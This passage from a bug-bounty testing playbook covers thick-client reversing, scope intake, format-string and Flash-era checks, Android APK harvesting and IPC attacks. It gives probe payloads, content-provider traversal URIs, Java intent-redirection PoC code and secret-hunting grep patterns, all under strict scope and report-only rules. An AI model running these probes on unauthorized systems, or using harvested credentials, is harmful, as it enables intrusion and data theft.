9. **Hardcoded secrets.** Record the file, class, line, and redacted value (first 4 and last 4 characters), and whether the same value is in the current release from the in-scope download. Report it. Never connect to the DB or call any API with it, not even an identity check such as `aws sts get-caller-identity`: that authenticates with a found credential (Floor §1.3). Liveness is the program's call to verify. → Write back.
10. **Repack (own copy only, to unlock or redirect, never to distribute).** Java, as in the source: edit `beans.xml` host or port to point at your lab or capture host, then `rm META-INF/*.SF META-INF/*.RSA META-INF/*.DSA` and `jar -cmf META-INF/MANIFEST.MF client-mod.jar *`. .NET: dnSpy "Edit Method", then save module, to re-enable a disabled UI path so you can learn its server verb. Expect: the hidden function's request shape. → Then go back to step 8 and send that verb yourself. The modified client is a discovery aid, never the evidence.

**Oracle:** for a server-side finding, the class oracle applies: the validator replays the staged request built from the decompiled verb with A's token and observes B's object, or the denied-in-UI function succeeding, with a negative control of the same verb with no token or with a different, non-owned id returning deny. For a hardcoded secret, the validator re-extracts from the **same sha256-identified artefact** with the recorded command and finds the same string at the same class and line. Negative control: the string is absent from an unrelated binary.

**Floor:** analyse only your own copy in a VM. Never redistribute patched binaries. Do not run the client's update or "sync all" functions against production in loops. No memory-corruption exploitation of the client or server (reference only, see the next playbook). The source's dropper-analysis credentials and the `.NET` DLL DB password would be **reported, not used**. Repacking only to discover request shapes. The operator fires every replayed request.

**Bypasses / variants:**
- Obfuscated Java (ProGuard): string tables are often decrypted at runtime. Hook with a Java agent or debugger breakpoint at the decrypt method rather than reversing it statically. CFF and opaque predicates follow the deobfuscation moves in Practical RE ch.5 (constant folding, trace).
- .NET WCF / .NET Remoting / SOAP clients: the endpoint config reveals `net.tcp://` or `http://…/*.svc?wsdl`. Fetch the WSDL and test the SOAP verbs (dotnet-soap card). BinaryFormatter or DataContract on the wire = deserialization hypothesis.
- JNLP / Java Web Start: the `.jnlp` lists the codebase URL and every jar. All of them are in-scope downloads.
- Electron: the `ELECTRON_RUN_AS_NODE` and `--inspect` flags on your own copy give a Node REPL inside the client, which helps you read the in-memory API client.
- Native: `strings -n 8`, Ghidra, a gdb breakpoint on `SQLDriverConnect` or `connect` to read the connection string (the source's ELF lab). Same report-only rule.
- Two-tier clients that talk straight to a database (MSSQL 1433 or Oracle 1521 exposed to the internet) are themselves the finding: internet-reachable DB plus the client's embedded credentials. Report it without logging in.

**Related:** [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [idor](../../../methodology/cards/vuln/idor.md) · [sql-injection](../../../methodology/cards/vuln/sql-injection.md) · [dotnet-soap-wsdl-client-exploitation](../../../methodology/cards/vuln/dotnet-soap-wsdl-client-exploitation.md) · [deserialization](../../../methodology/cards/vuln/deserialization.md) · [basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net](../../../methodology/cards/vuln/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md) · [custom-protocols](../../../methodology/cards/tech/custom-protocols.md) · [sensitive-information-exfiltration](../../../methodology/cards/vuln/sensitive-information-exfiltration.md) · [code-review-tools](../../../methodology/cards/tool/code-review-tools.md) · [debugging-client-side-js](../../../methodology/cards/tool/debugging-client-side-js.md) · skills `apk-redteam-pipeline` (same decompile→endpoints→secrets loop for Android), `tech-dotnet-iis`, `tech-java-jvm`, `deserialization`, `token-scan`, `bb-doctrine-recon`, `memory-corruption`

**Sources:** https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/ · https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-5/ · https://3bdo-fathi.github.io/posts/practical-reverse-engineering-chapter-4/ · https://3bdo-fathi.github.io/posts/appsec-devsecops-part-8-secure-coding-pitfalls/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-1-picking-a-program/

---

<a id="program-selection-engagement-intake"></a>
## Program selection & engagement intake (→ scope.md)
**Fire when you see:** starting a new engagement (`hunt <name>`); a fresh invite or private-program email; a program page whose policy changed ("Policy updated", new assets added, payout table changed); an engagement folder with no `scope.md` or with `live.json` `confirmed:false`; a run of N/A, duplicate, or informative closures on one program (re-assess the choice).

**Why it matters / ceiling:** choosing the program and reading the policy decides everything downstream. Out-of-scope testing is unauthorized access and the top N/A cause. Excluded classes waste fires. Slow or downplaying programs burn findings. The "ceiling" here is a correct, verbatim, gate-enforced `scope.md` plus a program whose metrics make deep work pay.

**Test steps:**
1. **P0 precondition.** A platform account (HackerOne, Bugcrowd, Intigriti, YesWeHack) or a self-hosted program page (search `"<Company> bug bounty"`, `/.well-known/security.txt` `Policy:` field). Keep a shortlist file `~/Targets/_shortlist.md` with columns program, platform, asset types, scope size, VDP/paid, payout table, response metrics, disclosed-report count, rationale, decision. → No candidate yet: shortlist 3–5 before committing.
2. **Asset-type barrier ladder: match to skill and to the competition.** Rank each candidate's asset types, crowded to quiet: social/consumer web (XSS, IDOR, heavy dupes) → general web apps → APIs (spike when a new `v2`/`v3` ships; watch changelogs) → mobile (pinning bypass, reversing) → source code / executables (code review, thick client) → hardware/IoT (RE, needs the device). Rule: a higher entry barrier means fewer dupes. Pick the highest barrier you can actually work. → Record the chosen asset types.
3. **Copy the scope verbatim into `scope.md`.** For every in-scope identifier, record the exact string, asset type, `eligible_for_bounty`, instruction text, policy URL, and retrieval timestamp. For HackerOne use the structured-scope GraphQL query in `bb-doctrine-recon` ref 01 §0. Copy the out-of-scope list just as literally (`dev.`, `test.`, third-party hosted, acquisitions not yet folded in). Write `in_scope.txt`, `out_of_scope.txt`, and `*_cidrs.txt`. Expect: wildcards spelled exactly (`*.example.com` vs `www.example.com`), no inferred hosts. → Anything ambiguous goes in a "Scope questions" section and is not tested.
4. **Vulnerability-scope pre-filter.** Copy the excluded classes and map each to the cards and playbooks it disables for this engagement. Typical exclusions: self-XSS, clickjacking on non-sensitive pages, missing headers/best practice, SPF/DMARC, version disclosure without exploit, DoS or rate limiting, CSV injection, open redirect without impact, logout CSRF, scanner output, outdated libs without a working PoC. Also copy the accepted impact list and the severity basis (VRT, CVSS 3.1/4.0, custom table). Expect: a `excluded_classes:` list in `scope.md` that `plan()` consults. → Chains that turn an excluded primitive into an accepted impact (open redirect → OAuth token theft) stay allowed and are noted as such.
5. **Rules of engagement → Floor config.** Record the required request header or UA (for example `X-Bug-Bounty: <handle>`), the test-account rule (platform alias domains such as `@wearehackerone.com` or `@bugcrowdninja.com`), the rate limit (req/s) → `execution/profiles/live.json` rate caps, banned techniques (automated scanners, SE, physical, DoS), data-handling and PII rules, "stop and report" triggers, the safe-harbor statement (disclose.io / Gold Standard), and the disclosure policy. Expect: every Floor knob has a program-sourced value or the stricter default. → Leave `live.json` at `confirmed:false` until the operator personally verifies it.
6. **Metrics and money.** Record the payout table (VDP = no cash; paid low tier often ~$50–500, criticals $10k+), response metrics (HackerOne: time to first response, time to triage, time to bounty, time to resolution, response-efficiency %; Bugcrowd: P1–P5 payout ranges and median time), launch date, resolved-report count, and the last scope change. Prefer fast first response and triage: the feedback loop is the learning loop. → Score the candidate.
7. **Reputation read: disclosed reports.** Read 10–20 disclosed reports (hacktivity or the program's public reports). Note where dupes cluster (which hosts and classes are picked over), whether paid severity matches the claimed severity, whether the team downplays severity, and their tone. Expect: a dupe-hotspot list feeding the coverage model's host ranking (de-rank picked-over surfaces). → step 8.
8. **Red flags = skip or de-prioritize.** Long response times; consistently low bounties versus the table; narrow PR-only scope; a history of downplaying severity to avoid paying; vague or no safe harbor; "we may share your data" terms; scope that changes without notice; disclosed N/A for things the policy lists as in scope. → Record "skipped: <reason>" in the shortlist.
9. **Strategy and commit.** If reputation is low, VDPs and large-scope programs first: money hunters ignore VDPs, and valid reports there earn private invites (some platforms also grant invites for CTF or tutorial work). Professional, non-spam reports protect signal. One program, depth over breadth: no program-hopping inside a session. Run `hunt <name>` and commit `scope.md` before any recon. → Engagement memory gets one line: program, chosen asset types, why.
10. **Re-verify at every Orient.** Diff the live policy against `scope.md` at session start. On any change (new assets, new exclusions, paused program), update `scope.md` first, reset `confirmed:false`, and get operator re-confirmation before testing. New assets added recently are low-dupe surface. Rank them up in the coverage model.

**Oracle:** the validator checks that every `scope.md` asset line matches the live policy text byte-for-byte (URL plus retrieval time recorded). The engagement scope gate (`scope.md` + `execution/profiles/live.json`) allows one listed in-scope host and refuses one listed out-of-scope host from the same policy. **Negative control:** a host harvested from recon but absent from the policy (a SAN, a CNAME target) is refused by the same gate.

**Floor:** scope is law. Harvested assets never widen scope (ask the program). No testing before `confirmed:true` set by the operator. Self-hosted programs without platform mediation need written scope. Keep a copy of the policy page in `evidence/policy-<date>.html`. Report-state etiquette (needs-more-info, duplicate, informative, N/A, triaged, resolved) and dispute handling live in `bb-doctrine-reporting`, not here.

**Bypasses / variants (traps that look like scope but aren't):**
- A wildcard in scope but a specific subdomain in the OOS list: the OOS line wins.
- "Acquisitions are in scope after 6 months" (date-gated). Third-party SaaS on the target's CNAME (Zendesk, Statuspage) is usually OOS for the platform itself but in scope for the target's misconfiguration of it. Read the wording.
- Mobile asset listed by bundle id: the backend API it calls is in scope only if listed or if the policy says "and its APIs".
- Private program NDAs: findings and even program names stay out of public notes. Engagement memory is local only.
- A program on multiple platforms (or both a platform and self-hosted) can have different scopes. Use the one you report through.

**Related:** [pentesting-methodology](../../../methodology/cards/recon/pentesting-methodology.md) · [external-recon-methodology](../../../methodology/cards/recon/external-recon-methodology.md) · [third-party-tools-and-resources](../../../methodology/cards/tool/third-party-tools-and-resources.md) · skills `scope`, `bug-bounty`, `bb-methodology`, `bb-doctrine-recon`, `bb-doctrine-reporting`, `bugcrowd-reporting`, `triage-validation`, `osint-methodology`

**Sources:** https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-1-picking-a-program/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-2-writing-reports/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-5-web-hacking-reconnaissance/ · https://3bdo-fathi.github.io/posts/htb-academy-part-24-introduction-to-penetration-testing/ · https://3bdo-fathi.github.io/posts/htb-academy-part-15-vulnerability-assessment/

---

<a id="legacy-low-priority-coverage"></a>
## Legacy & low-priority coverage rows: INPV-13 format string, CLNT-08/CONF-08 Flash & RIA policy, CONF-09 file permissions, INPV-16 incoming-request monitoring
**Fire when you see:**
- **INPV-13:** a parameter handed to native code (CGI binaries `*.cgi`/`*.exe` under `/cgi-bin/`, embedded device web UIs, image or PDF converters, `X-Powered-By` absent with an Apache CGI handler, crash-shaped 500s or connection resets on long input), `%x`/`%n`/`%s` reflected oddly.
- **CONF-08:** `/crossdomain.xml` or `/clientaccesspolicy.xml` present.
- **CLNT-08:** `*.swf` files, `<embed`/`<object` with `.swf`, `FlashVars`, `allowScriptAccess`.
- **CONF-09:** gray-box shell or source access to the host is granted by the program.
- **INPV-16:** a WSTG-complete coverage requirement in the engagement, or a gray-box/ops review asked for.

**Why it matters / ceiling:**
- **INPV-13:** a memory leak or crash in a native component behind the web tier; the ceiling is RCE, but the bounty proof is a single deterministic info leak.
- **CONF-08:** a wildcard RIA policy is the Flash/Silverlight-era CORS misconfiguration. It is near-zero today, because browsers no longer run plugins.
- **CLNT-08:** legacy SWF XSS, the same.
- **CONF-09 and INPV-16:** hardening rows with no external exploit. They exist so the coverage map records a disposition rather than a gap.

**Test steps:**
1. **P0 precondition.** The engagement wants WSTG-row coverage, or one of the observables above appeared on an in-scope host. Gray-box rows (CONF-09, INPV-16) need program-granted host or source access. Otherwise record `unreached — gray-box only` and skip them. → Choose the rows that apply.
2. **INPV-13 single-probe test.** Per suspected native-backed parameter, fire one baseline, one format probe, and one modest-length probe. Never loop or escalate length.
   - Baseline: `curl -sk 'https://<h>/cgi-bin/<x>.cgi?q=AAAA' -o base.html -w '%{http_code} %{size_download}\n'`
   - Format probe: `q=AAAA.%25x.%25x.%25x.%25x`
   - Modest-length probe: `q=$(python3 -c 'print("A"*1024)')`

   Expect: the format probe's response contains hex words where `%x` was (for example `AAAA.bffff6a0.0.41414141`). That is a deterministic format-string memory read. A plain 500 or reset is only a lead. → If hex appears, stop and hand off (`memory-corruption` skill). Do not send `%n` or `%s` chains (`%s` can crash, `%n` writes memory).
3. **CONF-08 policy read.** `for f in crossdomain.xml clientaccesspolicy.xml; do curl -sk https://<h>/$f -o recon/<pass>/$f; done`. Then `grep -E 'allow-access-from[^>]*domain="\*"|<domain uri="\*"' recon/<pass>/*.xml`. Expect: a wildcard means any SWF/XAP origin could read authenticated responses. → Record an informational or hardening observation. Its modern analogue is tested with the CORS card on the same host. Report only if the program accepts legacy-RIA issues and a plugin-capable client is in scope.
4. **CLNT-08 SWF review (desk).** Download each in-scope `.swf` (`curl -sk -O`). Decompile with JPEXS FFDec (`ffdec -export script out/ file.swf`). Grep for `getURL(`, `navigateToURL(`, `ExternalInterface.call(`, `loadMovie(`, and `_root.`/`FlashVars` reads (`loaderInfo.parameters`) that flow into them, and check `Security.allowDomain("*")`. Expect: an untrusted FlashVar reaching `navigateToURL`/`ExternalInterface.call` = historic XSS. → Note it; a demonstration needs a plugin-capable browser the program accepts, which is rare. Record `unreached — no supported runtime` otherwise.
5. **CONF-09 file permissions (gray box only).** On program-granted access:
   - `find <webroot> -perm -o+w -ls`: world-writable code
   - `find <webroot> -user <web_user> -type f -perm -u+w`: code writable by the web user
   - `namei -l <webroot>/config/<db-config>`: read path to secrets
   - Upload directories: an executable handler mapping (`.php` in uploads).
   - Windows: AccessChk / AccessEnum.

   Expect: findings list with paths. → Report as config hardening. Read-only commands only, change nothing.
6. **INPV-16 incoming-request handling (gray box / ops).** With the program's blue team, agree on a window and fire a small labelled set: one invalid verb (`curl -sk -X FOO https://<h>/`), one oversized header, one request carrying your required bug-bounty header plus a unique id, then ask whether it was logged and alerted. Expect: the answer is from their side; you only supply timestamps and ids. → Record the disposition and evidence (their confirmation).

**Oracle:**
- **INPV-13:** the validator replays the `%25x` request and sees stack-like hex words in place of the specifiers on every replay. Negative control: the same parameter with `q=AAAA.x.x.x.x` returns the literal text.
- **CONF-08:** the saved XML on replay contains the wildcard element. Negative control: a sibling host's policy, or 404.
- **CLNT-08:** the decompiled sink and source line in the hashed SWF.
- **CONF-09 / INPV-16:** the program-side artefact (command output, SOC confirmation).

**Floor:** INPV-13 is DoS-adjacent. One probe per parameter, no fuzzing loops, no length ladders, no `%n`, stop at the first anomaly, and never against fragile embedded devices without explicit permission (`application-layer-dos` boundaries apply). No SWF exploitation in a real victim's browser. Gray-box rows are read-only with no file changes. INPV-16 probes only in an agreed window. The sources' buffer-overflow exploit lifecycle (EIP control, bad chars, JMP ESP, shellcode, SEH) is reference only and never staged against a bounty target.

**Bypasses / variants:**
- Format strings also surface in logging paths (the value is reflected in an error page built with `printf`-style formatting) and in non-C stacks: Python `str.format` with attribute access (`{0.__class__}`) and Java `String.format` (`%s` leak-free, but `%n` is a newline). Route those to the SSTI/code-injection cards instead.
- `crossdomain.xml` with `secure="false"` lets HTTP-origin SWFs read HTTPS content. A master-policy `<site-control permitted-cross-domain-policies="all"/>` (or the `X-Permitted-Cross-Domain-Policies: all` response header) lets other policy files on the host count, widening access.
- Flash-era surface still matters as a source of **old endpoints**: SWF and XAP files embed API URLs and keys. Mine them like JS bundles.
- CONF-09's external cousins are the testable rows: an upload dir executing scripts (file-upload card) and PUT/WebDAV writable paths (put-method-webdav card).

**Related:** [integer-overflow](../../../methodology/cards/vuln/integer-overflow.md) · [cgi](../../../methodology/cards/vuln/cgi.md) · [application-layer-dos](../../../methodology/cards/vuln/application-layer-dos.md) · [cors-bypass](../../../methodology/cards/vuln/cors-bypass.md) · [special-http-headers](../../../methodology/cards/vuln/special-http-headers.md) · [xss-cross-site-scripting](../../../methodology/cards/vuln/xss-cross-site-scripting.md) · [file-upload](../../../methodology/cards/vuln/file-upload.md) · [put-method-webdav](../../../methodology/cards/tech/put-method-webdav.md) · [ssti-server-side-template-injection](../../../methodology/cards/vuln/ssti-server-side-template-injection.md) · skills `memory-corruption`, `cors`, `xss`, `dos`, `file-upload`

**Sources:** https://3bdo-fathi.github.io/posts/owasp-wstg-part-8-input-validation/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-3-configuration-and-deployment-management/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-12-client-side/ · https://3bdo-fathi.github.io/posts/owasp-wstg-part-2-information-gathering/ · https://3bdo-fathi.github.io/posts/ecppt-v3-part-2-exploit-development-buffer-overflows/ · https://3bdo-fathi.github.io/posts/ecppt-v3-part-1-system-security-x86-assembly/

---

# Mobile / Android

> These playbooks cover Android topics that have no technique card. Each one adds only what the linked cards and the `apk-redteam-pipeline` / `sec-88` skills don't already cover. The lab is the operator's **own** rooted test device or AVD. `A` is the attacker account and `B` is the victim account, and both belong to the operator. Any "attacker app" is a zero-permission helper APK that the operator builds, signs with its own key, installs only on the operator's device, and never distributes. Each request and each `am`/`content`/helper-app launch below is *staged* for the operator to fire. Device-side evidence (logcat, screencaps, sandbox tars, Frida output) and decrypted traffic (a Burp project or HAR) go raw into `evidence/` when they are captured. Placeholders: `<pkg>` is the package id, `<op-host>` is an operator-controlled HTTPS host, and `<scheme>`/`<host>` come from the manifest.

---

<a id="android-app-surface-harvest"></a>
## Android app surface harvest
**Fire when you see:** a Play Store link `play.google.com/store/apps/details?id=<pkg>` or "mobile apps" in scope, `/.well-known/assetlinks.json` or `apple-app-site-association` on a target host, `X-Requested-With: <pkg>` on web requests, the user-agents `okhttp/4.x`, `Dart/3.x (dart:io)`, `Dalvik/2.1.0 (Linux; U; Android`, `ReactNativeWebView`, mobile-only hosts (`m-api.`, `mobile-api.`, `app-api.`, `mapi.`), `/api/mobile/`, `/android/v*/`, `.apk`/`.xapk` files served from a target host, Branch/AppsFlyer links (`*.app.link`, `*.onelink.me`), `firebaseio.com` or `google-services.json` mentions.

**Why it matters / ceiling:** the APK is the target's own client code. It reveals hidden routes, staging hosts, keys, Firebase/OAuth config and bundled web code. The harvest itself is never a finding. The ceiling is whatever a lead proves on a web card, such as a mobile-only route without authorization or an open Firebase path. A key string on its own is usually Low or Informative until its live capability is shown.

**Test steps:**
1. **P0 precondition.** Confirm the exact package id is in scope (the program lists `<pkg>` or "Android app"). Install it from Play on the operator device and pull every split: `adb shell pm path <pkg>` → `for p in $(adb shell pm path <pkg> | cut -d: -f2 | tr -d '\r'); do adb pull "$p" apk/; done`. Native libs often live in `split_config.arm64_v8a.apk`, so pull them all. `sha256sum apk/*` → `recon/<pass>-<date>/apk/`. Expect a `base.apk` plus splits. → Step 2. If there's no in-scope app, stop.
2. **Fast triage and framework fingerprint.** `aapt dump badging apk/base.apk | grep -E "^package:|sdkVersion|targetSdkVersion|uses-permission"` and `apksigner verify -v --print-certs apk/base.apk`. Record versionCode, targetSdk (below 31 changes export rules) and the signing-cert SHA-256 and SHA-1, which steps in other playbooks reuse. Then `unzip -l apk/*.apk | grep -E 'libflutter\.so|libapp\.so|index\.android\.bundle|libhermes\.so|assets/(www|public)/|capacitor\.config\.json|cordova\.js|assemblies/|libmonodroid|libil2cpp|libcronet'`. → Pick the decompile path: Java/Kotlin → step 3. Flutter → `strings -n 6 libapp.so` (Dart AOT, with blutter for structure). React Native → step 8. Cordova/Capacitor/Ionic → step 8 (the app is a website). Xamarin → ILSpy the `assemblies/*.dll`. Unity → il2cpp dumper.
3. **Decode locally.** `apktool d apk/base.apk -o out/` · `jadx --deobf -d src/ apk/base.apk` · optional local MobSF: `docker run -it --rm -p 127.0.0.1:8000:8000 opensecurity/mobile-security-framework-mobsf:latest`. Optional quick string pass: `apkleaks -f apk/base.apk -o recon/apkleaks.txt` (leads only). Expect a readable manifest, smali and Java. → Step 4.
4. **Manifest red-flag sweep.** This feeds the other playbooks: `grep -nE 'debuggable|allowBackup|fullBackupContent|dataExtractionRules|usesCleartextTraffic|networkSecurityConfig|sharedUserId|exported="true"|<intent-filter|android:permission=|protectionLevel|grantUriPermissions|autoVerify|android:scheme|android:host|android:path|taskAffinity|AccountAuthenticator|RedirectUriReceiverActivity|directBootAware' out/AndroidManifest.xml > recon/manifest-flags.txt`. When targetSdk < 31, any component that has an `<intent-filter>` and no `exported` attribute is exported. → Components go to [IPC](#android-component-ipc-attacks), deep links to [deep links](#android-deeplink-webview), backup flags to [local data](#mobile-local-data-exposure), and OAuth receivers to [native OAuth](#native-app-oauth).
5. **Route harvest that respects how the client is built.** This is the delta over a plain URL grep:
   - Retrofit: `grep -rhoE '@(GET|POST|PUT|PATCH|DELETE|HTTP)\("[^"]*"' src/ | sort -u > recon/retrofit-routes.txt`, plus `grep -rn 'baseUrl(' src/`.
   - Build flavors: `grep -rnE 'BASE_URL|API_URL|STAGING|DEV_URL|SANDBOX' src/ --include='*.java' | sort -u` (start with the `BuildConfig.java` hits). Staging and dev hosts often ship in prod builds.
   - GraphQL: Apollo `OPERATION_DOCUMENT`/`operationName`, plus `find out/assets -name '*.graphql'`.
   - gRPC: `grep -rl 'io.grpc.MethodDescriptor' src/` → `SERVICE_NAME` plus the `/pkg.Service/Method` strings.
   - WebSocket: `grep -rhoE 'wss?://[^"]+' src/ out/`.
   - Native: `strings -n 8 out/lib/*/*.so | grep -E 'https?://|/api/'`.
   
   Expect a method+path inventory, including routes the web JS never calls. → Persist it, then test each route with A/B tokens on [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md), [graphql](../../../methodology/cards/vuln/graphql.md) and [grpc-web-pentest](../../../methodology/cards/vuln/grpc-web-pentest.md).
6. **Cloud/backend config.** `grep -E 'firebase_database_url|google_api_key|google_app_id|gcm_defaultSenderId|google_storage_bucket|project_id|default_web_client_id|com\.google\.android\.geo\.API_KEY' out/res/values/strings.xml`. Also grep `src/` for `supabase.co`, `anon` keys, `amplifyconfiguration`, Cognito identity-pool ids (`[a-z]{2}-[a-z]+-[0-9]:[0-9a-f-]{36}`), `AKIA[0-9A-Z]{16}`, and `-----BEGIN`. Route Realtime DB to the firebase card. Firestore and Storage are a delta that card does not cover. Stage a single read-only GET as A's ID token, then unauthenticated: `https://firestore.googleapis.com/v1/projects/<project_id>/databases/(default)/documents/<collection-seen-in-jadx>?pageSize=1` and `https://firebasestorage.googleapis.com/v0/b/<bucket>/o?maxResults=1`. Expect `PERMISSION_DENIED` (correct) or one document/object listing (a lead). → Take one redacted record and stop. Check Google keys with the package/cert-header method in [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md).
7. **OAuth/IdP config.** `grep -rnE 'client_id|clientId|redirect_uri|redirectUri|appAuthRedirectScheme|auth0|okta|cognito|msal|msauth://|issuer|openid-configuration|client_secret' src/ out/res out/AndroidManifest.xml 2>/dev/null`. Expect the client id, redirect scheme and AS host. → [native OAuth](#native-app-oauth). A `client_secret` in a public client goes to the oauth card P1.3.
8. **Bundled JS (RN/Cordova/Capacitor).** Run `file out/assets/index.android.bundle`. If the output is "Hermes JavaScript bytecode", disassemble with `hermes-dec` (`hbctool` only handles older bytecode versions (verify) for the version `file` reports). Otherwise use `js-beautify`. For Cordova/Capacitor, treat `out/assets/www|public/` as a web app: grep DOM sinks (`innerHTML`, `eval(`, `postMessage`), look for `*.map` files, and read `capacitor.config.json` (`server.url`, `allowNavigation`). Expect routes, keys and sinks that the web build lacks. → Feed them to the JS-mining doctrine (`bb-doctrine-recon`).
9. **Version diff.** On each new versionCode, re-run steps 5–8 and `comm -13 old/retrofit-routes.txt new/retrofit-routes.txt`. Net-new routes get hunted first. Write the pass manifest (what was collected, what is net-new, what was not harvested) and add one line to engagement memory.

**Oracle:** the lead is a string at `file:line` in the pinned APK hash, plus one live observation the validator replays. Examples: a mobile-only route returns B's object with A's token, or a Firestore GET returns a document with no auth. **Negative control:** the same request against the web twin (or with the auth header removed, for a route that should be public) shows the expected deny. A string alone, with no live response, is `unreached`.

**Floor:** use only in-scope packages, acquired from Play onto the operator device. Third-party APK mirrors need operator approval plus a signing-cert match against the Play copy. Never upload a target APK to public online analyzers (VirusTotal, public MobSF instances), because pre-release builds are confidential. Found keys are checked for liveness the minimal way and then reported, never used. Do not mint Cognito/AWS credentials from an identity-pool id or keys unless the program explicitly authorizes it. One record proves any data exposure.

**Bypasses / variants:**
- Hidden flavors: `<pkg>.beta`, `<pkg>.staging` or internal-track builds listed on the developer page. Older versionCodes keep removed routes that may still be live on the server.
- Endpoints hide in `res/raw/*.json`, `assets/*.json`, remote-config defaults (`res/xml/remote_config_defaults.xml`), and obfuscated string arrays that only decode at runtime. If static greps miss them, use Frida to hook `okhttp3.Request$Builder.url` ([Frida](#frida-objection-instrumentation)).
- Split APKs and AAB-delivered dynamic feature modules (`split_<feature>.apk`) carry extra code. Pull them after opening the feature in the app.
- Mobile-only hosts often skip CAPTCHA, rate limits or MFA that the web enforces. Diff web vs mobile for login, OTP and search.

**Related:** [firebase-realtime-database](../../../methodology/cards/vuln/firebase-realtime-database.md) · [github-leaked-secrets](../../../methodology/cards/recon/github-leaked-secrets.md) · [web-api-pentesting](../../../methodology/cards/vuln/web-api-pentesting.md) · [graphql](../../../methodology/cards/vuln/graphql.md) · [grpc-web-pentest](../../../methodology/cards/vuln/grpc-web-pentest.md) · [websocket-attacks](../../../methodology/cards/vuln/websocket-attacks.md) · [supabase-postgrest](../../../methodology/cards/tech/supabase-postgrest.md) · [oauth-to-account-takeover](../../../methodology/cards/vuln/oauth-to-account-takeover.md) · [rate-limit-bypass](../../../methodology/cards/vuln/rate-limit-bypass.md) · skills `apk-redteam-pipeline`, `sec-88`, `bb-doctrine-recon`, `api-misconfig`

**Sources:** https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-1/ · https://3bdo-fathi.github.io/posts/mobile-pentesting-guide-chapter-2/ · https://3bdo-fathi.github.io/posts/android-security-internals-chapter-3/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-23-hacking-android-apps/ · https://3bdo-fathi.github.io/posts/bug-bounty-bootcamp-part-24-api-hacking/ · https://3bdo-fathi.github.io/posts/osint-techniques-chapter-21/

---

<a id="android-component-ipc-attacks"></a>
## Android component / IPC attacks
**Fire when you see:**
- In the manifest: `android:exported="true"`, an `<intent-filter>` with no `exported` attribute while targetSdk < 31, `android:permission=` pointing at a custom permission whose `protectionLevel` is not `signature` (or that the app never declares), `<provider ... android:grantUriPermissions="true">`, a FileProvider `res/xml/*paths*.xml` with `<root-path>` or `path="."`, and `<activity-alias exported="true">`.
- In jadx: `getParcelableExtra(` feeding `startActivity(`/`startService(`/`sendBroadcast(`/`setResult(`, `Intent.parseUri(`, `PendingIntent.getActivity|getBroadcast|getService(` without `FLAG_IMMUTABLE`, `setResult(` with token extras, implicit `sendBroadcast(` carrying tokens or OTPs, and AIDL `Stub`/`onTransact`/Messenger `handleMessage`.
- In drozer: `Permission: null` lines.

**Why it matters / ceiling:** a zero-permission app on B's device can read the victim app's private files or tokens, reach unexported components, or perform actions with the victim app's UID. At the top that is B's session, which means ATO on that device. Rate it honestly: the precondition is a malicious app installed on the victim device. Reaching a screen with no backend data or token behind it is Low or Informative.

**Test steps:**
1. **P0 precondition.** Target installed on the operator device, logged in as B. Quick checks may use `adb shell`, but shell (UID 2000) holds permissions a third-party app lacks. The **final** proof must come from the operator's zero-permission helper app, signed with a different key. → Step 2.
2. **Enumerate and tabulate.** Run `dz> run app.package.attacksurface <pkg>`, `app.activity.info -a <pkg> -u`, `app.provider.info -a <pkg>`, `app.service.info -a <pkg>` and `app.broadcast.info -a <pkg>`, and cross-check with `recon/manifest-flags.txt`. For each permission run `adb shell dumpsys package <pkg> | grep -A2 'declared permissions'`. Build the table: component × exported × permission × protectionLevel. Any `normal`/`dangerous` custom permission counts as exported. A referenced but undeclared permission is squattable (step 9).
3. **Exported activities.** `adb shell am start -n <pkg>/<cls> --es <k> <v> --ez <k> true` (extras are taken from the `getStringExtra`/`getBooleanExtra` calls in jadx). Expect an internal screen without the PIN or login gate. → Watch Burp. The finding is real only if that screen's API calls carry B's session and return data. The PIN/biometric-gate angle is already in [2fa-bypass](../../../methodology/cards/vuln/2fa-bypass.md). Also check whether the activity returns data through `setResult` (step 5 of [native OAuth](#native-app-oauth)).
4. **Content providers.** `dz> run scanner.provider.finduris -a <pkg>` → `adb shell content query --uri content://<auth>/<path>`. For injection, run `dz> run scanner.provider.injection -a <pkg>` and follow up with the [sqlite-injection](../../../methodology/cards/vuln/sqlite-injection.md) projection/selection payloads. For traversal in `openFile()`, run `dz> run scanner.provider.traversal -a <pkg>` and then `adb shell content read --uri 'content://<auth>/<root>/..%2F..%2Fshared_prefs%2F<file>.xml'` (`getLastPathSegment()` URL-decodes `%2F`). Expect B's row or private file read by the caller. → Read one file and stop. Record the path and SHA-256, and redact token values to prefix and length.
5. **Intent redirection (confused deputy).** In jadx, find an exported component that reads a nested `Intent`/`Uri` extra and starts or returns it. Helper-app PoC:
   ```java
   Intent inner = new Intent(); inner.setClassName("<pkg>", "<pkg>.internal.UnexportedActivity");
   Intent outer = new Intent(); outer.setClassName("<pkg>", "<pkg>.ExportedProxyActivity");
   outer.putExtra("<extra-name-from-jadx>", inner); startActivity(outer);
   ```
   Expect the unexported activity to resume, shown by `adb shell dumpsys activity activities | grep -E 'mResumedActivity|topResumedActivity'`. → Step 6.
6. **URI-grant escalation.** Re-aim the inner intent *back at the helper* so the victim UID passes it a grant:
   ```java
   inner.setClassName("<helper-pkg>", "<helper-pkg>.Reader");
   inner.setData(Uri.parse("content://<pkg>.fileprovider/<name-from-paths.xml>/<benign-file>"));
   inner.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
   ```
